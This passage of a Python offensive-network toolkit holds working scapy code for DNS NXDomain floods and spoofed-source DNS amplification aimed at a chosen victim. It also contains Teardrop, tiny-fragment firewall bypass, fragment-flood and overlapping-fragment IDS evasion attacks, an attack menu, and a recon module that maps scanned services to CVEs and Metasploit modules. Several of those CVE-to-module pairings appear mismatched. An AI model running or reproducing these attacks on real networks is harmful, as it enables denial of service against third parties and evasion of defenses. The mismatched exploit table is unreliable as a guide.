            sniff(iface=iface, filter=f"udp port 53",
                  prn=inject_response, store=False,
                  stop_filter=lambda _: stop_dns.is_set())
        except KeyboardInterrupt:
            stop_dns.set()

        print(f"\n  [✓] Stopped. Injections: {poisoned[0]}")

    elif mode == "2":
        # ── NXDomain flood ────────────────────────────────────────────────────
        target_dns  = safe_input("  Target DNS server IP: ").strip()
        base_domain = safe_input("  Base domain (e.g. target.com): ").strip() or "target.com"
        rate        = safe_int("  Queries per second [default=100]: ", default=100)
        count       = safe_int("  Total queries (0=infinite) [default=1000]: ", default=1000)
        interval    = 1.0 / max(rate, 1)

        if not target_dns:
            print("  [!] DNS server IP required."); press_enter(); return
        if safe_input(f"\n  NXDomain flood {target_dns}? [y/N]: ").strip().lower() != "y":
            return

        sent = 0
        stop_nx = threading.Event()
        print(f"\n  [✓] NXDomain flood → {target_dns} — Ctrl+C to stop\n")
        try:
            n = 0
            while not stop_nx.is_set():
                if count > 0 and n >= count:
                    break
                # Random subdomain guaranteed to not exist
                sub = "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=12))
                qname = f"{sub}.{base_domain}."
                txid  = random.randint(0, 65535)
                pkt   = (IP(src=our_ip, dst=target_dns) /
                         UDP(sport=random.randint(1024,65535), dport=53) /
                         DNS(id=txid, rd=1, qd=DNSQR(qname=qname, qtype="A")))
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=_iface_mac(iface)) / pkt,
                      iface=iface, verbose=False)
                sent += 1
                n    += 1
                print(f"\r  Queries: {sent:>8}  last: {qname[:40]:<40}   ",
                      end="", flush=True)
                time.sleep(interval)
        except KeyboardInterrupt:
            pass
        print(f"\n\n  [✓] NXDomain flood done. Queries: {sent}")

    elif mode == "3":
        # ── Amplification probe ───────────────────────────────────────────────
        victim_ip    = safe_input("  Victim IP (spoofed source): ").strip() or our_ip
        resolvers_raw = safe_input("  Open resolver IPs (comma-sep) [default: 8.8.8.8,1.1.1.1]: ").strip()
        resolvers    = [r.strip() for r in resolvers_raw.split(",") if r.strip()] or ["8.8.8.8", "1.1.1.1"]
        query_type   = safe_input("  Query type [ANY/TXT/DNSKEY, default=ANY]: ").strip().upper() or "ANY"
        probe_domain = safe_input("  Domain to query [default=google.com]: ").strip() or "google.com"
        count        = safe_int("  Probes per resolver [default=5]: ", default=5)

        if safe_input(f"\n  Send {count} spoofed queries per resolver (victim={victim_ip})? [y/N]: ").strip().lower() != "y":
            return

        sent = 0
        print(f"\n  [✓] Amplification probe — responses will go to {victim_ip}\n")
        for resolver in resolvers:
            for i in range(count):
                pkt = (IP(src=victim_ip, dst=resolver) /
                       UDP(sport=random.randint(1024,65535), dport=53) /
                       DNS(id=random.randint(0,65535), rd=1,
                           qd=DNSQR(qname=f"{probe_domain}.", qtype=query_type)))
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=_iface_mac(iface)) / pkt,
                      iface=iface, verbose=False)
                sent += 1
                print(f"\r  [{sent}]  {victim_ip} → {resolver}  {query_type} {probe_domain}   ",
                      end="", flush=True)
                time.sleep(0.1)
        print(f"\n\n  [✓] Probe done. Packets sent: {sent}")
        print(f"  Check {victim_ip} for incoming DNS responses to measure amplification.")

    press_enter()


# ── [33] FRAGMENTATION ATTACKS ────────────────────────────────────────────────
# Exploit IP fragmentation reassembly bugs in target OS network stacks.
#
# [A] Teardrop:
#   Overlapping fragments with crafted offset/length such that the second
#   fragment's data overlaps with the first in an impossible way.
#   Vulnerable stacks (Win 3.1, Win 95, NT 4.0, old Linux) crash or reboot.
#
# [B] Tiny Fragment:
#   First fragment so small (< 8 bytes) that the TCP header is split across
#   two fragments. Many firewall/IDS rules only inspect the first fragment.
#   If the firewall reassembles lazily, the TCP flags may not be visible
#   in fragment 1 → firewall passes it → target sees the full SYN/ACK.
#
# [C] Fragment Flood:
#   Send a very high volume of fragments that never complete (no final fragment).
#   Target must hold incomplete datagrams in reassembly buffer (default 30-60s).
#   Buffer exhaustion → legitimate packets dropped.
#
# [D] Overlapping Fragment:
#   Modern evasion: fragment 1 contains benign payload, fragment 2 overlaps
#   with different payload. IDS sees fragment 1 and approves; target's
#   reassembly policy picks fragment 2 → different final packet than IDS saw.

def netattack_fragmentation(iface=None):
    _netattack_header("FRAGMENTATION ATTACKS")
    print(f"  Exploit IP reassembly bugs and evade packet inspection.\n")

    if not HAS_NET:
        print("  [!] scapy not available."); press_enter(); return

    def_iface, our_ip, _ = _get_default_iface_and_ip()
    iface = iface or safe_input(f"  Interface [{def_iface}]: ").strip() or def_iface

    print(f"  Mode:")
    print(f"  [A] Teardrop      — overlapping fragments → old stack crash")
    print(f"  [B] Tiny fragment — split TCP header → firewall bypass")
    print(f"  [C] Fragment flood — fill reassembly buffer → DoS")
    print(f"  [D] Overlap evade  — IDS sees payload A, target gets payload B")
    mode = safe_input("  Mode [A/B/C/D, default=A]: ").strip().upper() or "A"

    target_ip = safe_input("  Target IP: ").strip()
    if not target_ip:
        print("  [!] Target IP required."); press_enter(); return

    if mode == "A":
        # ── Teardrop ─────────────────────────────────────────────────────────
        count = safe_int("  Teardrop packet sets to send [default=50]: ", default=50)
        if safe_input("\n  Send Teardrop? [y/N]: ").strip().lower() != "y":
            return

        sent = 0
        print(f"\n  [✓] Teardrop attack — Ctrl+C to stop\n")
        try:
            for i in range(count):
                ip_id = random.randint(1, 65535)
                # Fragment 1: offset=0, MF=1, 24 bytes data
                frag1 = (IP(dst=target_ip, id=ip_id, flags="MF",
                            proto=17, frag=0) /
                         Raw(load=b"\x00" * 24))
                # Fragment 2: offset overlaps with frag1 (offset=3 × 8 = 24 - 8 = 16)
                # This creates a 8-byte overlap that confuses vulnerable stacks
                frag2 = (IP(dst=target_ip, id=ip_id, flags=0,
                            proto=17, frag=3) /   # offset=3 → byte 24, overlaps frag1
                         Raw(load=b"\x00" * 4))

                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag1,
                      iface=iface, verbose=False)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag2,
                      iface=iface, verbose=False)
                sent += 2
                print(f"\r  Sets: {i+1:>6}/{count}  Frames: {sent:>8}   ",
                      end="", flush=True)
                time.sleep(0.02)
        except KeyboardInterrupt:
            pass
        print(f"\n\n  [✓] Teardrop done. Frames: {sent}")

    elif mode == "B":
        # ── Tiny Fragment ─────────────────────────────────────────────────────
        target_port = safe_int("  Target port [default=80]: ", default=80)
        count       = safe_int("  Packets to send [default=100]: ", default=100)
        if safe_input("\n  Send tiny fragment bypass? [y/N]: ").strip().lower() != "y":
            return

        sent = 0
        print(f"\n  [✓] Tiny fragment — Ctrl+C to stop\n")
        try:
            for i in range(count):
                ip_id = random.randint(1, 65535)
                # Fragment 1: only first 8 bytes of TCP header (src/dst port + seq)
                # Flags field is in bytes 12-13 → NOT in this fragment
                tcp_hdr = struct.pack("!HHII",
                                      random.randint(1024,65535),  # src port
                                      target_port,                  # dst port
                                      random.randint(0,2**32-1),   # seq
                                      0)                            # ack (partial)
                frag1 = (IP(dst=target_ip, id=ip_id, flags="MF",
                            proto=6, frag=0) /
                         Raw(load=tcp_hdr[:8]))   # only 8 bytes — no flags visible

                # Fragment 2: rest of TCP header including SYN flag
                tcp_rest = tcp_hdr[8:] + struct.pack("!BBHHH",
                                                      0x50,   # data offset=5, reserved=0
                                                      0x02,   # flags=SYN
                                                      65535,  # window
                                                      0, 0)   # checksum, urgent
                frag2 = (IP(dst=target_ip, id=ip_id, flags=0,
                            proto=6, frag=1) /    # offset=1 → byte 8
                         Raw(load=tcp_rest))

                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag1, iface=iface, verbose=False)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag2, iface=iface, verbose=False)
                sent += 2
                print(f"\r  [{i+1:>6}/{count}]  Frames: {sent:>8}   ",
                      end="", flush=True)
                time.sleep(0.02)
        except KeyboardInterrupt:
            pass
        print(f"\n\n  [✓] Tiny fragment done. Frames: {sent}")

    elif mode == "C":
        # ── Fragment Flood ────────────────────────────────────────────────────
        rate     = safe_int("  Fragments per second [default=500]: ", default=500)
        duration = safe_int("  Duration seconds [default=30]: ", default=30)
        if safe_input("\n  Fragment flood? [y/N]: ").strip().lower() != "y":
            return

        stop_ff   = threading.Event()
        sent      = [0]
        interval  = 1.0 / max(rate, 1)

        print(f"\n  [✓] Fragment flood — filling reassembly buffer — Ctrl+C to stop\n")
        start = time.time()
        try:
            while not stop_ff.is_set():
                if time.time() - start > duration:
                    break
                ip_id  = random.randint(1, 65535)
                offset = random.randint(1, 8000) * 8   # random offset, MF=1, never final
                frag   = (IP(dst=target_ip, id=ip_id, flags="MF",
                             proto=17, frag=offset // 8) /
                          Raw(load=bytes(random.getrandbits(8) for _ in range(64))))
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag,
                      iface=iface, verbose=False)
                sent[0] += 1
                print(f"\r  Fragments: {sent[0]:>10}  Elapsed: {time.time()-start:>5.1f}s   ",
                      end="", flush=True)
                time.sleep(interval)
        except KeyboardInterrupt:
            pass
        finally:
            stop_ff.set()
        print(f"\n\n  [✓] Fragment flood done. Fragments: {sent[0]}")

    elif mode == "D":
        # ── Overlapping Fragment Evasion ──────────────────────────────────────
        payload_ids  = safe_input("  IDS-safe payload (fragment 1) [default=GET / HTTP/1.0]: ").strip() or "GET / HTTP/1.0"
        payload_real = safe_input("  Real payload (fragment 2, overlaps) [default=GET /admin HTTP/1.0]: ").strip() or "GET /admin HTTP/1.0"
        target_port  = safe_int("  Target port [default=80]: ", default=80)
        count        = safe_int("  Packet sets [default=20]: ", default=20)

        if safe_input("\n  Send overlapping fragment evasion? [y/N]: ").strip().lower() != "y":
            return

        sent = 0
        print(f"\n  [✓] Overlap evasion — IDS sees '{payload_ids[:30]}', target gets '{payload_real[:30]}'\n")
        try:
            for i in range(count):
                ip_id = random.randint(1, 65535)
                pay1  = payload_ids.encode().ljust(32, b" ")[:32]
                pay2  = payload_real.encode().ljust(32, b" ")[:32]

                # Fragment 1: offset=0, MF=1, benign payload (IDS inspects this)
                frag1 = (IP(dst=target_ip, id=ip_id, flags="MF",
                            proto=6, frag=0) /
                         Raw(load=pay1))
                # Fragment 2: offset=2 (byte 16), overlaps last 16 bytes of frag1
                # Target reassembles using "last fragment wins" policy
                frag2 = (IP(dst=target_ip, id=ip_id, flags=0,
                            proto=6, frag=2) /
                         Raw(load=pay2))

                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag1, iface=iface, verbose=False)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / frag2, iface=iface, verbose=False)
                sent += 2
                print(f"\r  [{i+1}/{count}]  Frames: {sent}   ", end="", flush=True)
                time.sleep(0.05)
        except KeyboardInterrupt:
            pass
        print(f"\n\n  [✓] Overlap evasion done. Frames: {sent}")

    press_enter()


# ── NetAttack main menu ───────────────────────────────────────────────────────

def netattack_menu(iface=None):
    while True:
        clear()
        print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
        print(f"  ║   NETATTACK — IP / NETWORK LAYER FRAMEWORK                   ║")
        print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
        print(f"  For authorized penetration testing and lab environments only.\n")
        print(f"  [1]  IP Spoofing          — forge source IP, single/random/subnet/reflector")
        print(f"  [2]  SYN Flood            — multi-threaded TCP backlog exhaustion")
        print(f"  [3]  ICMP Redirect        — poison victim routing cache via type-5 redirect")
        print(f"  [4]  Routing Protocol     — RIPv1/v2 injection, OSPF hello spoof")
        print(f"  [5]  DNS Poisoning        — race cache poison, NXDomain flood, amplification")
        print(f"  [6]  Fragmentation        — Teardrop, tiny fragment, flood, overlap evasion")
        print(f"  [0]  Back\n")

        ch = safe_input("  Choose: ").strip()
        if   ch == "1": netattack_ip_spoof(iface)
        elif ch == "2": netattack_syn_flood(iface)
        elif ch == "3": netattack_icmp_redirect(iface)
        elif ch == "4": netattack_routing(iface)
        elif ch == "5": netattack_dns_poison(iface)
        elif ch == "6": netattack_fragmentation(iface)
        elif ch == "0": return



# ══════════════════════════════════════════════════════════════════════════════
#  AUTO RECON + EXPLOIT SUGGESTER
#  Automated reconnaissance pipeline:
#    Phase 1 — Host discovery from detected WiFi networks
#    Phase 2 — Nmap service/version/OS detection scan
#    Phase 3 — CVE correlation against running service versions
#    Phase 4 — Exploit suggestion with ExploitDB IDs + Metasploit modules
#    Phase 5 — Full HTML + JSON report generation
# ══════════════════════════════════════════════════════════════════════════════

import urllib.request, urllib.parse, urllib.error
import xml.etree.ElementTree as ET
import json as _json
import html as _html

RECON_DIR = "/tmp/wifi_captures/recon"

# ── Static CVE/Exploit knowledge base ────────────────────────────────────────
# Format: (service_pattern, version_pattern, cve, cvss, description, edb_id, msf_module)
# Checked via regex against nmap "product version" strings.
# Covers the most commonly encountered vulnerable services in LAN/WiFi environments.

_CVE_DB = [
    # ── Web servers ───────────────────────────────────────────────────────────
    ("Apache httpd", r"2\.4\.(4[0-9]|[0-3][0-9]|[0-9])\b",
     "CVE-2021-41773", 9.8, "Path traversal + RCE on Apache 2.4.49",
     "50383", "exploit/multi/http/apache_normalize_path_rce"),
    ("Apache httpd", r"2\.4\.50\b",
     "CVE-2021-42013", 9.8, "Path traversal bypass + RCE on Apache 2.4.50",
     "50406", "exploit/multi/http/apache_normalize_path_rce"),
    ("Apache httpd", r"2\.[0-3]\.",
     "CVE-2017-7679", 9.8, "mod_mime buffer overread, Apache < 2.4.26",
     "42745", "auxiliary/scanner/http/apache_mod_cgi_bash_env"),
    ("nginx", r"1\.(1[0-8]|[0-9])\.",
     "CVE-2021-23017", 7.7, "1-byte heap OOB write in nginx resolver < 1.20.1",
     "49953", None),
    ("nginx", r"1\.([0-9]\.|1[0-6]\.)",
     "CVE-2019-9511", 7.5, "HTTP/2 Data Dribble DoS, nginx < 1.17.3",
     None, "auxiliary/dos/http/slowloris"),
    ("Microsoft IIS", r"[5-8]\.",
     "CVE-2017-7269", 10.0, "IIS 6.0 WebDAV buffer overflow RCE",
     "41738", "exploit/windows/iis/iis_webdav_scstoragepathfromurl"),
    ("Microsoft IIS", r"10\.",
     "CVE-2022-21907", 9.8, "HTTP Protocol Stack RCE, Windows Server 2019/2022",
     None, "exploit/windows/http/http_sys_chunked_rce"),

    # ── SSH ───────────────────────────────────────────────────────────────────
    ("OpenSSH", r"[1-6]\.",
     "CVE-2016-6515", 7.5, "Infinite loop DoS in auth password, OpenSSH < 7.4",
     "40888", None),
    ("OpenSSH", r"[1-7]\.[0-6]",
     "CVE-2018-15473", 5.3, "Username enumeration via timing side-channel",
     "45233", "auxiliary/scanner/ssh/ssh_enumusers"),
    ("OpenSSH", r"[1-7]\.[0-3]",
     "CVE-2016-0777", 6.5, "UseRoaming info leak — private key theft client-side",
     "39569", None),
    ("OpenSSH", r"8\.[0-7]",
     "CVE-2023-38408", 9.8, "Remote code execution via ssh-agent forwarding",
     "51925", None),
    ("Dropbear", r"201[0-9]|202[0-0]",
     "CVE-2020-36254", 7.5, "Dropbear SSH < 2020.80 — public key auth bypass",
     None, None),

    # ── FTP ───────────────────────────────────────────────────────────────────
    ("vsftpd", r"2\.3\.4",
     "CVE-2011-2523", 10.0, "vsftpd 2.3.4 backdoor — smile :) in username triggers shell",
     "17491", "exploit/unix/ftp/vsftpd_234_backdoor"),
    ("ProFTPD", r"1\.3\.[0-5]",
     "CVE-2015-3306", 10.0, "ProFTPD mod_copy unauthenticated file copy RCE",
     "36803", "exploit/unix/ftp/proftpd_modcopy_exec"),
    ("FileZilla Server", r"0\.",
     "CVE-2021-38381", 7.5, "FileZilla Server < 1.0 — directory traversal",
     None, None),

    # ── SMB / Windows ─────────────────────────────────────────────────────────
    ("Samba", r"[1-3]\.",
     "CVE-2017-7494", 9.8, "SambaCry — RCE via writable share, Samba 3.5–4.4",
     "42084", "exploit/linux/samba/is_known_pipename"),
    ("Samba", r"4\.[0-9]\.",
     "CVE-2021-44142", 9.9, "Samba heap RCE via vfs_fruit module, < 4.13.17",
     None, "exploit/multi/samba/usermap_script"),
    ("Microsoft Windows RPC", r"",
     "CVE-2022-26809", 9.8, "Windows RPC RCE — unauthenticated, port 445/135",
     None, "exploit/windows/dcerpc/ms03_026_dcom"),
    ("Microsoft-DS", r"",
     "CVE-2017-0144", 9.8, "EternalBlue — SMBv1 RCE (WannaCry vector)",
     "42315", "exploit/windows/smb/ms17_010_eternalblue"),
    ("Microsoft-DS", r"",
     "CVE-2020-0796", 10.0, "SMBGhost — SMBv3 compression RCE, Win 10 1903/1909",
     "48267", "exploit/windows/smb/smbghost_dce_rpc"),

    # ── Databases ─────────────────────────────────────────────────────────────
    ("MySQL", r"[1-4]\.|5\.[0-6]",
     "CVE-2012-2122", 5.1, "MySQL auth bypass — wrong password sometimes works",
     "19092", "auxiliary/scanner/mysql/mysql_authbypass_hashdump"),
    ("MySQL", r"5\.[0-7]\.|8\.0\.(1[0-9]|2[0-6])\b",
     "CVE-2016-6662", 9.8, "MySQL remote root code execution via config file",
     "40360", None),
    ("PostgreSQL", r"[1-9]\.[0-4]",
     "CVE-2019-9193", 7.2, "PostgreSQL COPY TO/FROM PROGRAM RCE (superuser)",
     "46813", "exploit/multi/postgres/postgres_copy_from_program_cmd_exec"),
    ("Microsoft SQL Server", r"",
     "CVE-2020-0618", 8.8, "SQL Server Reporting Services RCE",
     None, "exploit/windows/mssql/mssql_clr_payload"),
    ("Redis", r"[0-6]\.",
     "CVE-2022-0543", 10.0, "Redis Lua sandbox escape RCE (Debian/Ubuntu packages)",
     "51447", None),
    ("MongoDB", r"[1-3]\.",
     "CVE-2013-4650", 6.5, "MongoDB auth bypass — MONGODB-CR downgrade",
     None, "auxiliary/scanner/mongodb/mongodb_login"),

    # ── Remote access ─────────────────────────────────────────────────────────
    ("VNC", r"",
     "CVE-2006-2369", 7.5, "RealVNC auth bypass — SecurityType None accepted",
     "1601", "auxiliary/scanner/vnc/vnc_none_auth"),
    ("VNC", r"",
     "CVE-2019-15681", 7.5, "LibVNCServer memory leak — credentials exposed",
     "None", None),
    ("Telnet", r"",
     "CVE-1999-0619", 10.0, "Telnet cleartext auth — credentials captured passively",
     None, "auxiliary/scanner/telnet/telnet_login"),
    ("RDP|ms-wbt-server", r"",
     "CVE-2019-0708", 9.8, "BlueKeep — RDP pre-auth RCE, Win XP/7/2008",
     "47416", "exploit/windows/rdp/cve_2019_0708_bluekeep_rce"),
    ("RDP|ms-wbt-server", r"",
     "CVE-2020-0609", 9.8, "Windows RD Gateway pre-auth RCE",
     None, None),

    # ── Network infrastructure ────────────────────────────────────────────────
    ("SNMP", r"",
     "CVE-2017-6742", 8.8, "Cisco IOS SNMP RCE — community string required",
     "42562", "auxiliary/scanner/snmp/snmp_enumusers"),
    ("SNMP", r"",
     "CVE-2002-0013", 10.0, "SNMPv1 public community string — unauthenticated read/write",
     None, "auxiliary/scanner/snmp/snmp_enum"),
    ("Cisco", r"",
     "CVE-2018-0171", 9.8, "Cisco Smart Install RCE — unauthenticated port 4786",
     "44185", None),
    ("OpenVPN", r"2\.[0-4]\.",
     "CVE-2017-7521", 7.5, "OpenVPN < 2.4.3 — ASN.1 OOB read DoS/RCE",
     None, None),
    ("Fortinet|FortiGate", r"",
     "CVE-2022-40684", 9.8, "FortiOS auth bypass via crafted HTTP request",
     None, None),

    # ── IoT / embedded ────────────────────────────────────────────────────────
    ("GoAhead", r"[2-4]\.",
     "CVE-2021-42342", 9.8, "GoAhead web server RCE via CGI env variable injection",
     "50537", None),
    ("miniupnpd|MiniUPnP", r"",
     "CVE-2019-12107", 7.5, "MiniUPnP stack overflow via crafted HTTP request",
     None, None),
    ("Lighttpd", r"1\.[0-4]\.",
     "CVE-2022-22707", 7.5, "Lighttpd < 1.4.64 — connection handler use-after-free",
     None, None),
    ("Hikvision", r"",
     "CVE-2021-36260", 9.8, "Hikvision IP camera unauthenticated RCE via /SDK/webLanguage",
     "50441", None),
    ("Netgear", r"",
     "CVE-2021-34991", 8.8, "Netgear router pre-auth buffer overflow",
     None, None),

    # ── Applications ─────────────────────────────────────────────────────────
    ("PHP", r"[1-7]\.[0-3]",
     "CVE-2019-11043", 9.8, "PHP-FPM + nginx path info RCE — no auth required",
     "47553", "exploit/multi/http/php_fpm_rce"),
    ("PHP", r"8\.0\.[0-9]\b|8\.1\.[0-9]\b",
     "CVE-2022-31625", 9.8, "PHP 8.x — pg_query() use-after-free RCE",
     None, None),
    ("Tomcat", r"[1-8]\.|9\.(0\.[0-9]{1,2})\b",
     "CVE-2020-1938", 9.8, "Ghostcat — AJP connector arbitrary file read/inclusion",
     "48143", "exploit/multi/http/tomcat_mgr_upload"),
    ("Tomcat", r"[1-9]\.",
     "CVE-2017-12617", 9.8, "Tomcat JSP upload bypass + RCE via PUT method",
     "42966", "exploit/multi/http/tomcat_jsp_upload_bypass"),
    ("Jenkins", r"",
     "CVE-2019-1003000", 8.8, "Jenkins Sandbox bypass + RCE via Groovy script",
     "46453", "exploit/multi/http/jenkins_script_console"),
    ("Elasticsearch", r"[0-6]\.",
     "CVE-2014-3120", 9.8, "Elasticsearch < 1.6 — dynamic script RCE",
     "33370", None),
    ("Log4j|log4j", r"",
     "CVE-2021-44228", 10.0, "Log4Shell — JNDI injection RCE in Log4j 2.x (Log4Shell)",
     "51183", "exploit/multi/misc/log4shell_header_injection"),
    ("Struts", r"[1-2]\.",
     "CVE-2017-5638", 10.0, "Apache Struts2 Content-Type RCE (Equifax breach)",
     "41570", "exploit/multi/http/struts2_content_type_ognl"),
    ("Spring", r"",
     "CVE-2022-22965", 9.8, "Spring4Shell — Spring Framework RCE via ClassLoader",
     "50799", None),
    ("Drupal", r"[6-8]\.",
     "CVE-2018-7600", 9.8, "Drupalgeddon2 — unauthenticated RCE, Drupal < 7.58/8.5.1",
     "44449", "exploit/unix/webapp/drupal_drupalgeddon2"),
    ("WordPress", r"",
     "CVE-2022-21661", 8.8, "WordPress 5.8.3 — SQL injection via WP_Query",
     None, "auxiliary/scanner/http/wordpress_scanner"),
]


# ── Helper: check tool availability ──────────────────────────────────────────

def _check_tool(name: str) -> bool:
    return run(f"which {name}").returncode == 0


# ── Phase 1: Host discovery ───────────────────────────────────────────────────

def _discover_hosts(subnet: str, method: str = "ping") -> list:
    """
    Discover live hosts in subnet.
    Methods: ping (fast), arp (LAN only), nmap (thorough)
    Returns list of IP strings.
    """
    hosts = []
    if method == "arp":
        r = run(f"arp-scan --localnet -I $(ip route | awk '/default/{{print $5}}' | head -1) 2>/dev/null | grep -E '^[0-9]'")
        for line in r.stdout.splitlines():
            parts = line.split()
            if parts:
                hosts.append(parts[0])
    elif method == "nmap":
        r = run(f"nmap -sn {subnet} -oG - 2>/dev/null | awk '/Up$/{{print $2}}'")
        hosts = [l.strip() for l in r.stdout.splitlines() if l.strip()]
    else:
        # fping or nmap ping sweep
        r = run(f"nmap -sn --min-rate 500 {subnet} -oG - 2>/dev/null | awk '/Up$/{{print $2}}'")
        hosts = [l.strip() for l in r.stdout.splitlines() if l.strip()]
    return list(set(h for h in hosts if h))


# ── Phase 2: Nmap scan ────────────────────────────────────────────────────────

def _nmap_scan(host: str, scan_type: str = "standard") -> dict:
    """
    Run nmap against host, parse XML output.
    Returns dict: {port: {state, service, product, version, extrainfo, ostype, cpe}}
    """
    ensure_dir(RECON_DIR)
    xml_out = f"{RECON_DIR}/{host.replace('.','_')}.xml"

    profiles = {
        "quick":    f"nmap -sV --version-intensity 3 -T4 -F --open -oX {xml_out} {host}",
        "standard": f"nmap -sV --version-intensity 5 -sC -T4 -p- --open -oX {xml_out} {host}",
        "deep":     f"nmap -sV --version-intensity 9 -sC -O -A -T4 -p- --open -oX {xml_out} {host}",
        "stealth":  f"nmap -sS -sV --version-intensity 5 -T2 -p 21,22,23,25,53,80,110,111,135,139,143,443,445,993,995,1723,3306,3389,5900,8080,8443 --open -oX {xml_out} {host}",
        "udp":      f"nmap -sU -sV --version-intensity 3 -T4 --top-ports 100 --open -oX {xml_out} {host}",
    }

    cmd = profiles.get(scan_type, profiles["standard"])
    result = run(cmd)

    services = {}
    try:
        tree = ET.parse(xml_out)
        root = tree.getroot()

        for port_el in root.findall(".//port"):
            state_el  = port_el.find("state")
            if state_el is None or state_el.get("state") != "open":
                continue

            portid   = int(port_el.get("portid", 0))
            protocol = port_el.get("protocol", "tcp")
            svc_el   = port_el.find("service")

            svc = {
                "state":     "open",
                "protocol":  protocol,
                "service":   "",
                "product":   "",
                "version":   "",
                "extrainfo": "",
                "ostype":    "",
                "cpe":       [],
                "scripts":   {},
            }
            if svc_el is not None:
                svc["service"]   = svc_el.get("name", "")
                svc["product"]   = svc_el.get("product", "")
                svc["version"]   = svc_el.get("version", "")
                svc["extrainfo"] = svc_el.get("extrainfo", "")
                svc["ostype"]    = svc_el.get("ostype", "")
                svc["cpe"]       = [c.text for c in svc_el.findall("cpe") if c.text]

            for script_el in port_el.findall("script"):
                sid = script_el.get("id", "")
                out = script_el.get("output", "")
                svc["scripts"][sid] = out

            services[f"{portid}/{protocol}"] = svc

        # OS detection
        os_matches = []
        for osm in root.findall(".//osmatch"):
            os_matches.append({
                "name":     osm.get("name", ""),
                "accuracy": osm.get("accuracy", "0"),
            })
        if os_matches:
            services["__os__"] = os_matches

    except Exception as e:
        services["__error__"] = str(e)

    return services


# ── Phase 3 + 4: CVE correlation + exploit suggestion ─────────────────────────

def _match_cves(services: dict) -> list:
    """
    Match running services against _CVE_DB.
    Returns list of finding dicts, sorted by CVSS descending.
    """
    import re as _re
    findings = []

    for port_key, svc in services.items():
        if port_key.startswith("__"):
            continue

        product   = svc.get("product", "")
        version   = svc.get("version", "")
        svc_name  = svc.get("service", "")
        full_str  = f"{product} {version} {svc_name} {svc.get('extrainfo','')}"

        for (svc_pat, ver_pat, cve, cvss, desc, edb_id, msf) in _CVE_DB:
            # Match service pattern
            if not _re.search(svc_pat, full_str, _re.IGNORECASE):
                continue
            # Match version pattern (empty = always matches)
            if ver_pat and not _re.search(ver_pat, version, _re.IGNORECASE):
                continue

            finding = {
                "port":        port_key,
                "product":     product or svc_name,
                "version":     version,
                "cve":         cve,
                "cvss":        cvss,
                "description": desc,
                "edb_id":      edb_id,
                "msf_module":  msf,
                "refs": {
                    "nvd":       f"https://nvd.nist.gov/vuln/detail/{cve}",
                    "exploitdb": f"https://www.exploit-db.com/exploits/{edb_id}" if edb_id else None,
                    "msf":       f"use {msf}" if msf else None,
                }
            }
            findings.append(finding)

    # Deduplicate by CVE+port, sort by CVSS descending
    seen = set()
    unique = []
    for f in sorted(findings, key=lambda x: x["cvss"], reverse=True):
        key = f"{f['cve']}|{f['port']}"
        if key not in seen:
            seen.add(key)
            unique.append(f)

    return unique


# ── CVE API lookup (live, optional) ──────────────────────────────────────────

def _nvd_lookup(cpe_str: str, max_results: int = 5) -> list:
    """
    Query NVD API 2.0 for CVEs matching a CPE string.
    Returns list of {cveId, cvss, description} dicts.
    Gracefully returns [] on any network failure.
    """
    try:
        base = "https://services.nvd.nist.gov/rest/json/cves/2.0"
        params = urllib.parse.urlencode({
            "cpeName":       cpe_str,
            "resultsPerPage": max_results,
        })
        url = f"{base}?{params}"
        req = urllib.request.Request(
            url,
            headers={"User-Agent": "wifi-suite-recon/1.0"}
        )
        with urllib.request.urlopen(req, timeout=8) as resp:
            data = _json.loads(resp.read())

        results = []
        for vuln in data.get("vulnerabilities", []):
            cve_data = vuln.get("cve", {})
            cve_id   = cve_data.get("id", "")
            desc     = next((d["value"] for d in cve_data.get("descriptions", [])
                             if d.get("lang") == "en"), "")
            # CVSS v3 score
            metrics = cve_data.get("metrics", {})
            cvss = 0.0
            for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
                m = metrics.get(key, [])
                if m:
                    cvss = m[0].get("cvssData", {}).get("baseScore", 0.0)
                    break
            results.append({"cve": cve_id, "cvss": cvss, "desc": desc})
        return sorted(results, key=lambda x: x["cvss"], reverse=True)
    except Exception:
        return []


# ── Phase 5: Report generation ───────────────────────────────────────────────

def _severity(cvss: float) -> str:
    if cvss >= 9.0: return "CRITICAL"
    if cvss >= 7.0: return "HIGH"
    if cvss >= 4.0: return "MEDIUM"
    if cvss > 0:    return "LOW"
    return "INFO"

def _severity_color(cvss: float) -> str:
    """ANSI color for terminal output."""
    if cvss >= 9.0: return "\033[1;31m"   # bold red
    if cvss >= 7.0: return "\033[0;31m"   # red
    if cvss >= 4.0: return "\033[0;33m"   # yellow
    return "\033[0;32m"                    # green

RESET = "\033[0m"


def _generate_report(scan_results: dict, output_dir: str) -> str:
    """
    Generate a full HTML + JSON report from scan results.
    scan_results: {host_ip: {"services": {...}, "findings": [...], "os": [...]}}
    Returns path to HTML report.
    """
    ensure_dir(output_dir)
    ts       = datetime.now().strftime("%Y%m%d_%H%M%S")
    json_path = f"{output_dir}/recon_{ts}.json"
    html_path = f"{output_dir}/recon_{ts}.html"

    # JSON dump
    with open(json_path, "w") as f:
        _json.dump(scan_results, f, indent=2, default=str)

    # HTML report
    total_hosts    = len(scan_results)
    total_findings = sum(len(v.get("findings", [])) for v in scan_results.values())
    critical_count = sum(1 for v in scan_results.values()
                         for f in v.get("findings", []) if f["cvss"] >= 9.0)
    high_count     = sum(1 for v in scan_results.values()
                         for f in v.get("findings", []) if 7.0 <= f["cvss"] < 9.0)

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Recon Report — {ts}</title>
<style>
  body {{ font-family: 'Courier New', monospace; background: #0d0d0d; color: #e0e0e0; margin: 0; padding: 20px; }}
  h1 {{ color: #ff4444; border-bottom: 2px solid #ff4444; }}
  h2 {{ color: #ff8800; margin-top: 30px; }}
  h3 {{ color: #00ccff; }}
